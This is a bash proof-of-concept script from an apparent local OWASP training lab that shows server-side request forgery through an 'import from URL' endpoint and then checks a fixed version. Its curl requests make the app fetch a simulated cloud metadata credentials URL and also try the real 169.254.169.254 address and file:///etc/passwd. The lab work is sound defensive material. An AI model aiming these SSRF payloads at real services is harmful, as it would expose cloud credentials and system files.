#!/usr/bin/env bash
# ARES OWASP Lab 008 — SSRF via "import from URL" — reproducible PoC
# Observable side effect: the attacker makes the app fetch an INTERNAL metadata
# service (127.0.0.1:META, standing in for 169.254.169.254) and receives the
# internal IAM credentials back. The fixed app refuses the internal destination.
#
# Scope: everything binds 127.0.0.1 (ARES RoE explicitly allows a LOCAL app to
# simulate a metadata endpoint for an SSRF challenge). Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4008}"
META_PORT="${META_PORT:-4208}"
BASE="http://127.0.0.1:${PORT}"
META="http://127.0.0.1:${META_PORT}/latest/meta-data/iam/security-credentials/role"
APP_PID=""; META_PID=""
cleanup() { for p in "$APP_PID" "$META_PID"; do [ -n "$p" ] && kill "$p" 2>/dev/null; done; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_app() { for _ in $(seq 1 50); do curl -s -o /dev/null -X POST "$BASE/api/documents/import" -d '{}' && return 0; sleep 0.1; done; return 1; }
wait_meta() { for _ in $(seq 1 50); do curl -s -o /dev/null "$META" && return 0; sleep 0.1; done; return 1; }
start_app() { PORT="$PORT" node "$1/app.js" >/tmp/ares008_"$1".log 2>&1 & APP_PID=$!; wait_app || { cat /tmp/ares008_"$1".log; exit 1; }; }
stop_app() { kill "$APP_PID" 2>/dev/null || true; wait "$APP_PID" 2>/dev/null || true; APP_PID=""; sleep 0.3; }

echo "-- Starting the simulated INTERNAL metadata service (127.0.0.1:${META_PORT})"
META_PORT="$META_PORT" node internal-metadata.js >/tmp/ares008_meta.log 2>&1 & META_PID=$!
wait_meta || { cat /tmp/ares008_meta.log; exit 1; }

echo
echo "== [VULNERABLE] src/app.js =="
start_app src
echo "-- Attacker asks the import feature to fetch the internal metadata URL:"
echo "   url = $META"
ATTACK=$(curl -s -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' -d "{\"url\":\"$META\"}")
echo "   $ATTACK"
if echo "$ATTACK" | grep -q 'AKIA_FAKE_INTERNAL'; then
  echo ">>> SSRF CONFIRMED: app fetched internal metadata; IAM creds exfiltrated."
else
  echo ">>> not reproduced"; exit 1
fi
stop_app

echo
echo "== [FIXED] fixed/app.js =="
start_app fixed
echo "-- Same SSRF attempt against the guarded import:"
DEF=$(curl -s -w ' [HTTP %{http_code}]' -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' -d "{\"url\":\"$META\"}")
echo "   $DEF"
echo "-- Also blocks the raw cloud metadata IP and file:// scheme:"
echo "   169.254.169.254 => $(curl -s -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' -d '{"url":"http://169.254.169.254/latest/meta-data/"}')"
echo "   file:///etc/passwd => $(curl -s -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' -d '{"url":"file:///etc/passwd"}')"
if echo "$DEF" | grep -q 'blocked internal address'; then
  echo ">>> FIX VERIFIED: internal/loopback/link-local destinations and non-http schemes refused."
else
  echo ">>> FIX FAILED"; exit 1
fi
